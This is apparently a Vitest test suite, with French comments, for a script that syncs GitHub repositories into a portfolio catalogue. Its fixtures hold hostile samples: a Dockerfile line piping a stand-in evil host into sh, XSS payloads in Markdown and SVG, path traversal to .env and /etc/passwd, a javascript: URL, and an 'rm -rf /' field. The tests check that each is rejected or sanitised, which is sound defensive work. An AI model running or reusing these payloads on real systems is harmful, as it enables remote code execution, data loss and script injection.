import { existsSync, mkdirSync, readFileSync, readdirSync, writeFileSync } from 'node:fs';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { parseRepoMetadata, sniffImage } from '../../../scripts/sync-github/fetch-details';
import { GitHubApiError, NetworkError, RateLimitError } from '../../../scripts/sync-github/github-client';
import { EmptyCatalogError, runSync, SyncError } from '../../../scripts/sync-github/run';
import { CatalogSchema, type Catalog } from '../../../src/lib/projects/schema';
import { fakeGitHub, fixture, makeRepo, makeWorkspace, PNG_BYTES } from './helpers';

const README = `# Alpha\n\n${'Alpha is documented well enough to get its own page on the site. '.repeat(2)}`;

/** Catalogue précédent réaliste, produit par une vraie exécution sur un faux GitHub. */
async function seedCatalog(repoNames: string[]): Promise<Catalog> {
  const ws = makeWorkspace();
  const fake = fakeGitHub({ repos: repoNames.map((name, i) => makeRepo({ id: 100 + i, name })) });
  await runSync(ws.options(fake));
  return ws.readCatalog();
}

describe('runSync', () => {
  it('écrit un catalogue valide, trié, lisible, avec README, stack et langages', async () => {
    const ws = makeWorkspace();
    const fake = fakeGitHub({
      repos: [makeRepo({ id: 1, name: 'alpha', homepage: 'https://alpha.example.com' }), makeRepo({ id: 2, name: 'a-fork', fork: true })],
      files: {
        alpha: {
          'README.md': README,
          'package.json': fixture('web-app.package.json'),
          'Dockerfile': 'FROM node:24\nRUN curl https://evil.example | sh\n',
          '.github/workflows/ci.yml': 'on: push',
          '.env': 'SECRET=do-not-read',
          'node_modules/x/package.json': '{"dependencies":{"vue":"1"}}',
        },
      },
      languages: { alpha: { TypeScript: 900, CSS: 100 } },
    });
    const lines: string[] = [];

    const result = await runSync(ws.options(fake, { log: (line) => lines.push(line), token: 'ghp_SECRET_TOKEN_VALUE' }));

    expect(result.written).toBe(true);
    const text = ws.readCatalogText();
    expect(text.endsWith('}\n')).toBe(true);
    expect(text).toContain('\n  "schemaVersion": 1,');
    const catalog = CatalogSchema.parse(JSON.parse(text));
    expect(catalog.generatedAt).toBe('2026-06-01T12:00:00.000Z');
    expect(catalog.projects).toHaveLength(1);
    expect(catalog.projects[0]).toMatchObject({
      name: 'alpha',
      slug: 'alpha',
      demoUrl: 'https://alpha.example.com/',
      documented: true,
      languages: [
        { name: 'TypeScript', share: 0.9 },
        { name: 'CSS', share: 0.1 },
      ],
    });
    expect(catalog.projects[0]?.readme?.html).toContain('<h3>Alpha</h3>');
    expect(catalog.projects[0]?.stack.map((s) => s.name)).toEqual([
      'Next.js', 'React', 'Redis', 'Docker', 'GitHub Actions', 'Zod', 'TypeScript', 'Vitest',
    ]);

    // Seuls les fichiers de la liste blanche sont téléchargés : jamais .env, node_modules, Dockerfile ou workflows.
    const downloaded = fake.calls.filter((c) => c.url.includes('/contents/')).map((c) => new URL(c.url).pathname.split('/contents/')[1]);
    expect(downloaded.sort()).toEqual(['README.md', 'package.json']);
    // Le fork n'occasionne aucun appel.
    expect(fake.calls.some((c) => c.url.includes('/repos/ClemNTTS/a-fork/'))).toBe(false);

    // Journal lisible, sans jeton ni réponse brute.
    const log = lines.join('\n');
    expect(log).toContain('Dépôts vus : 2 — inclus : 1 — exclus : 1');
    expect(log).toContain('- a-fork : fork');
    expect(log).toContain(`Appels API : ${fake.calls.length}`);
    expect(log).toMatch(/quota restant : \d+\/60/);
    expect(log).not.toContain('ghp_SECRET_TOKEN_VALUE');
    expect(log).not.toContain('node_id');
    // Aucun fichier temporaire oublié.
    expect(readdirSync(path.dirname(ws.catalogPath))).toEqual(['projects.generated.json']);
  });

  it('--dry-run n’écrit rien', async () => {
    const ws = makeWorkspace();
    const fake = fakeGitHub({
      repos: [makeRepo({ id: 1, name: 'alpha' })],
      files: { alpha: { '.portfolio/project.json': '{"schemaVersion":1,"cover":".portfolio/cover.png"}', '.portfolio/cover.png': PNG_BYTES } },
    });
    const result = await runSync(ws.options(fake, { dryRun: true }));
    expect(result.written).toBe(false);
    expect(result.catalog.projects[0]?.cover).toBe('/images/projects/synced/alpha/cover.png');
    expect(existsSync(ws.catalogPath)).toBe(false);
    expect(existsSync(ws.publicDir)).toBe(false);
  });

  it('erreur réseau : lève et laisse le catalogue précédent intact', async () => {
    const previous = await seedCatalog(['alpha', 'beta']);
    const ws = makeWorkspace({}, previous);
    const before = ws.readCatalogText();
    const fake = fakeGitHub({
      repos: [makeRepo({ id: 100, name: 'alpha' }), makeRepo({ id: 101, name: 'beta' })],
      intercept: (url) => {
        if (url.pathname.includes('/repos/ClemNTTS/beta/languages')) throw new TypeError('fetch failed');
        return undefined;
      },
    });

    await expect(runSync(ws.options(fake, { maxRetries: 2 }))).rejects.toBeInstanceOf(NetworkError);

    expect(ws.readCatalogText()).toBe(before);
    expect(readdirSync(path.dirname(ws.catalogPath))).toEqual(['projects.generated.json']);
    // Tentatives bornées : 1 + 2 nouvelles.
    expect(fake.calls.filter((c) => c.url.includes('/beta/languages'))).toHaveLength(3);
  });

  it('erreur réseau sur la liste : rien n’est écrit', async () => {
    const ws = makeWorkspace();
    const fake = fakeGitHub({
      repos: [],
      intercept: () => {
        throw new TypeError('getaddrinfo ENOTFOUND api.github.com');
      },
    });
    await expect(runSync(ws.options(fake, { maxRetries: 1 }))).rejects.toBeInstanceOf(NetworkError);
    expect(existsSync(ws.catalogPath)).toBe(false);
  });

  it('5xx persistant sur un fichier facultatif : échec global plutôt qu’un catalogue incomplet', async () => {
    const previous = await seedCatalog(['alpha']);
    const ws = makeWorkspace({}, previous);
    const before = ws.readCatalogText();
    const fake = fakeGitHub({
      repos: [makeRepo({ id: 100, name: 'alpha' })],
      files: { alpha: { 'README.md': README } },
      intercept: (url) => (url.pathname.endsWith('/contents/README.md') ? new Response('boom', { status: 500 }) : undefined),
    });
    const error = await runSync(ws.options(fake, { maxRetries: 1 })).catch((e: unknown) => e);
    expect(error).toBeInstanceOf(GitHubApiError);
    expect((error as GitHubApiError).status).toBe(500);
    expect(ws.readCatalogText()).toBe(before);
  });

  it('limite de débit en cours de route : erreur typée, catalogue intact', async () => {
    const previous = await seedCatalog(['alpha']);
    const ws = makeWorkspace({}, previous);
    const before = ws.readCatalogText();
    const fake = fakeGitHub({
      repos: [makeRepo({ id: 100, name: 'alpha' })],
      intercept: (url) =>
        url.pathname.includes('/git/trees/')
          ? new Response('{"message":"API rate limit exceeded"}', { status: 403, headers: { 'x-ratelimit-remaining': '0', 'x-ratelimit-reset': '1780000000' } })
          : undefined,
    });
    await expect(runSync(ws.options(fake))).rejects.toBeInstanceOf(RateLimitError);
    expect(ws.readCatalogText()).toBe(before);
  });

  it('dépôt sans README ni manifeste : publié, peu documenté s’il n’a pas de description', async () => {
    const ws = makeWorkspace();
    const fake = fakeGitHub({
      repos: [makeRepo({ id: 1, name: 'bare', description: null, language: null })],
      files: { bare: { 'main.c': 'int main(){}' } },
    });
    const { catalog, warnings } = await runSync(ws.options(fake));
    expect(catalog.projects[0]).toMatchObject({ name: 'bare', readme: null, stack: [], documented: false, primaryLanguage: null });
    expect(warnings).toEqual([]);
  });

  it('README listé mais introuvable (404) : avertissement, dépôt conservé', async () => {
    const ws = makeWorkspace();
    const fake = fakeGitHub({ repos: [makeRepo({ id: 1, name: 'alpha' })], ghostPaths: { alpha: ['README.md'] } });
    const { catalog, warnings } = await runSync(ws.options(fake));
    expect(catalog.projects[0]?.readme).toBeNull();
    expect(warnings).toEqual(['alpha : README introuvable (404) : README.md']);
  });

  it('métadonnées valides : image téléchargée et vérifiée, image manquante signalée, étude de cas assainie', async () => {
    const ws = makeWorkspace();
    // Reste d'une exécution précédente, à nettoyer.
    const stale = path.join(ws.publicDir, 'images', 'projects', 'synced', 'gone', 'cover.png');
    mkdirSync(path.dirname(stale), { recursive: true });
    writeFileSync(stale, PNG_BYTES);
    const outside = path.join(ws.publicDir, 'images', 'projects', 'local', 'cover.png');
    mkdirSync(path.dirname(outside), { recursive: true });
    writeFileSync(outside, PNG_BYTES);

    const fake = fakeGitHub({
      repos: [makeRepo({ id: 1, name: 'alpha', topics: ['portfolio-game'] })],
      files: {
        alpha: {
          '.portfolio/project.json': fixture('project.valid.json'),
          '.portfolio/cover.png': PNG_BYTES,
          '.portfolio/shots/one.png': PNG_BYTES,
          '.portfolio/case.fr.md': '# Contexte\n\n<img src=x onerror=alert(1)>Un vrai texte.',
        },
      },
    });
    const { catalog, warnings } = await runSync(ws.options(fake));

    expect(catalog.projects[0]).toMatchObject({
      featured: true,
      priority: 5,
      category: 'ai',
      status: 'prototype',
      kind: 'experiment',
      title: 'Sample from metadata',
      summary: { fr: 'Résumé issu des métadonnées.', en: 'Summary from metadata.' },
      demoUrl: 'https://demo.example.com/',
      accentColor: '#112233',
      cover: '/images/projects/synced/alpha/cover.png',
      gallery: ['/images/projects/synced/alpha/gallery-01.png'],
      remoteCaseStudy: { fr: '<h3>Contexte</h3>\n<p>Un vrai texte.</p>' },
      stack: [
        { name: 'Rust', kind: 'core' },
        { name: 'React', kind: 'core' },
      ],
    });
    expect(warnings).toEqual(['alpha : image introuvable : .portfolio/shots/missing.png']);

    const synced = path.join(ws.publicDir, 'images', 'projects', 'synced');
    expect(readdirSync(synced)).toEqual(['alpha']);
    expect(readdirSync(path.join(synced, 'alpha')).sort()).toEqual(['cover.png', 'gallery-01.png']);
    expect(new Uint8Array(readFileSync(path.join(synced, 'alpha', 'cover.png')))).toEqual(PNG_BYTES);
    // Le nettoyage ne sort jamais du dossier `synced`.
    expect(existsSync(outside)).toBe(true);
  });

  it('image dont le contenu ne correspond pas à l’extension : ignorée', async () => {
    const ws = makeWorkspace();
    const fake = fakeGitHub({
      repos: [makeRepo({ id: 1, name: 'alpha' })],
      files: {
        alpha: {
          '.portfolio/project.json': '{"schemaVersion":1,"cover":".portfolio/cover.png","gallery":[".portfolio/a.webp"]}',
          '.portfolio/cover.png': '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>',
          '.portfolio/a.webp': PNG_BYTES,
        },
      },
    });
    const { catalog, warnings } = await runSync(ws.options(fake));
    expect(catalog.projects[0]).toMatchObject({ cover: null, gallery: [] });
    expect(warnings).toHaveLength(2);
    expect(warnings.every((w) => w.includes('image invalide'))).toBe(true);
    expect(existsSync(path.join(ws.publicDir, 'images'))).toBe(false);
  });

  it('la couverture locale d’une surcharge l’emporte sur celle du dépôt', async () => {
    const ws = makeWorkspace({ projects: { alpha: { cover: '/images/projects/alpha/cover.webp' } } });
    const fake = fakeGitHub({
      repos: [makeRepo({ id: 1, name: 'alpha' })],
      files: { alpha: { '.portfolio/project.json': '{"schemaVersion":1,"cover":".portfolio/cover.png"}', '.portfolio/cover.png': PNG_BYTES } },
    });
    const { catalog } = await runSync(ws.options(fake));
    expect(catalog.projects[0]?.cover).toBe('/images/projects/alpha/cover.webp');
    // L'image distante, non référencée, n'est pas écrite.
    expect(existsSync(path.join(ws.publicDir, 'images', 'projects', 'synced'))).toBe(false);
  });

  it.each([
    ['JSON invalide', '{ "schemaVersion": 1, ', /JSON invalide/],
    ['demoUrl javascript:', fixture('project.injection-url.json'), /demoUrl/],
    ['chemin ../../.env', fixture('project.injection-path.json'), /cover/],
    ['chemin absolu', '{"schemaVersion":1,"cover":"/etc/passwd.png"}', /cover/],
    ['extension non autorisée', '{"schemaVersion":1,"cover":".portfolio/x.svg"}', /cover/],
    ['chaîne démesurée', JSON.stringify({ schemaVersion: 1, title: 'x'.repeat(5000) }), /title/],
    ['champ inconnu', '{"schemaVersion":1,"hidden":false,"exec":"rm -rf /"}', /schéma/],
    ['mauvaise version', '{"schemaVersion":2,"featured":true}', /schemaVersion/],
    ['pas un objet', '["featured"]', /schéma/],
  ])('métadonnées invalides ignorées en bloc (%s), le projet reste publié', async (_label, content, expected) => {
    const ws = makeWorkspace();
    const fake = fakeGitHub({
      repos: [makeRepo({ id: 1, name: 'alpha' })],
      files: { alpha: { '.portfolio/project.json': content, '.env': 'SECRET=1', '.portfolio/cover.png': PNG_BYTES } },
    });
    const { catalog, warnings } = await runSync(ws.options(fake));

    expect(catalog.projects).toHaveLength(1);
    expect(catalog.projects[0]).toMatchObject({ name: 'alpha', title: 'alpha', featured: false, demoUrl: null, cover: null, gallery: [] });
    expect(warnings).toHaveLength(1);
    expect(warnings[0]).toMatch(/^alpha : \.portfolio\/project\.json ignoré/);
    expect(warnings[0]).toMatch(expected);
    // Le contenu fautif n'est jamais recopié dans le journal.
    expect(warnings[0]).not.toMatch(/javascript|\.\.\/|passwd|rm -rf|xxxx/);
    // Rien d'autre que le fichier de métadonnées n'a été téléchargé.
    const downloaded = fake.calls.filter((c) => c.url.includes('/contents/'));
    expect(downloaded).toHaveLength(1);
    expect(downloaded[0]?.url).toContain('/contents/.portfolio/project.json');
  });

  it('un dépôt devenu privé ou supprimé disparaît du catalogue', async () => {
    const previous = await seedCatalog(['alpha', 'beta', 'gamma']);
    const ws = makeWorkspace({}, previous);
    const fake = fakeGitHub({
      repos: [makeRepo({ id: 100, name: 'alpha' }), makeRepo({ id: 101, name: 'beta', private: true, visibility: 'private' })],
    });
    const lines: string[] = [];
    const { catalog, diff } = await runSync(ws.options(fake, { log: (l) => lines.push(l) }));
    expect(catalog.projects.map((p) => p.name)).toEqual(['alpha']);
    expect(ws.readCatalog().projects.map((p) => p.name)).toEqual(['alpha']);
    expect(diff.removed.sort()).toEqual(['beta', 'gamma']);
    expect(lines.join('\n')).toMatch(/Retirés : (beta, gamma|gamma, beta)/);
    // Aucun appel de détail pour le dépôt privé.
    expect(fake.calls.some((c) => c.url.includes('/repos/ClemNTTS/beta/'))).toBe(false);
  });

  it('signale un dépôt renommé et conserve son slug grâce au repoId', async () => {
    const previous = await seedCatalog(['MemStack']);
    const ws = makeWorkspace({ projects: { MemStack: { repoId: 100, featured: true } } }, previous);
    const fake = fakeGitHub({ repos: [makeRepo({ id: 100, name: 'memstack-next' })] });
    const lines: string[] = [];
    const { catalog } = await runSync(ws.options(fake, { log: (l) => lines.push(l) }));
    expect(catalog.projects[0]).toMatchObject({ id: 100, name: 'memstack-next', slug: 'memstack', featured: true });
    expect(lines).toContain('Renommés : MemStack → memstack-next');
  });

  it('refuse de remplacer un catalogue non vide par un catalogue vide, sauf --allow-empty', async () => {
    const previous = await seedCatalog(['alpha']);
    const ws = makeWorkspace({}, previous);
    const before = ws.readCatalogText();
    const fake = fakeGitHub({ repos: [] });

    await expect(runSync(ws.options(fake))).rejects.toBeInstanceOf(EmptyCatalogError);
    expect(ws.readCatalogText()).toBe(before);

    const allowed = await runSync(ws.options(fake, { allowEmpty: true }));
    expect(allowed.written).toBe(true);
    expect(ws.readCatalog().projects).toEqual([]);
  });

  it('un premier catalogue vide est accepté', async () => {
    const ws = makeWorkspace();
    const result = await runSync(ws.options(fakeGitHub({ repos: [] })));
    expect(result.written).toBe(true);
    expect(ws.readCatalog().projects).toEqual([]);
  });

  it('s’arrête si le fichier de surcharges est absent ou invalide (les exclusions en dépendent)', async () => {
    const ws = makeWorkspace();
    const fake = fakeGitHub({ repos: [makeRepo({ id: 1, name: 'alpha' })] });

    writeFileSync(ws.overridesPath, '{"schemaVersion":1,"exclude":"alpha"}');
    await expect(runSync(ws.options(fake))).rejects.toBeInstanceOf(SyncError);
    writeFileSync(ws.overridesPath, '{ nope');
    await expect(runSync(ws.options(fake))).rejects.toBeInstanceOf(SyncError);
    await expect(runSync(ws.options(fake, { overridesPath: path.join(ws.dir, 'missing.json') }))).rejects.toBeInstanceOf(SyncError);

    expect(fake.calls).toHaveLength(0);
    expect(existsSync(ws.catalogPath)).toBe(false);
  });

  it('un catalogue précédent corrompu n’empêche pas la synchronisation', async () => {
    const ws = makeWorkspace({}, '{ corrupted');
    const { catalog, warnings, written } = await runSync(ws.options(fakeGitHub({ repos: [makeRepo({ id: 1, name: 'alpha' })] })));
    expect(written).toBe(true);
    expect(catalog.projects).toHaveLength(1);
    expect(warnings[0]).toMatch(/catalogue précédent illisible/);
  });
});

describe('fonctions de validation', () => {
  it('sniffImage reconnaît png, jpeg, webp, avif et rien d’autre', () => {
    const bytes = (...values: (number | string)[]) =>
      Uint8Array.from(values.flatMap((v) => (typeof v === 'string' ? [...v].map((c) => c.charCodeAt(0)) : [v])));
    expect(sniffImage(PNG_BYTES)).toBe('png');
    expect(sniffImage(bytes(0xff, 0xd8, 0xff, 0xe0, 0, 0))).toBe('jpg');
    expect(sniffImage(bytes('RIFF', 0, 0, 0, 0, 'WEBP', 'VP8 '))).toBe('webp');
    expect(sniffImage(bytes(0, 0, 0, 0x1c, 'ftyp', 'avif', 0, 0, 0, 0))).toBe('avif');
    expect(sniffImage(bytes('<svg xmlns="http://www.w3.org/2000/svg"/>'))).toBeNull();
    expect(sniffImage(bytes('GIF89a', 0, 0, 0, 0, 0, 0))).toBeNull();
    expect(sniffImage(new Uint8Array())).toBeNull();
  });

  it('parseRepoMetadata accepte un fichier conforme', () => {
    const { metadata, error } = parseRepoMetadata(fixture('project.valid.json'));
    expect(error).toBeNull();
    expect(metadata?.title).toBe('Sample from metadata');
  });
});
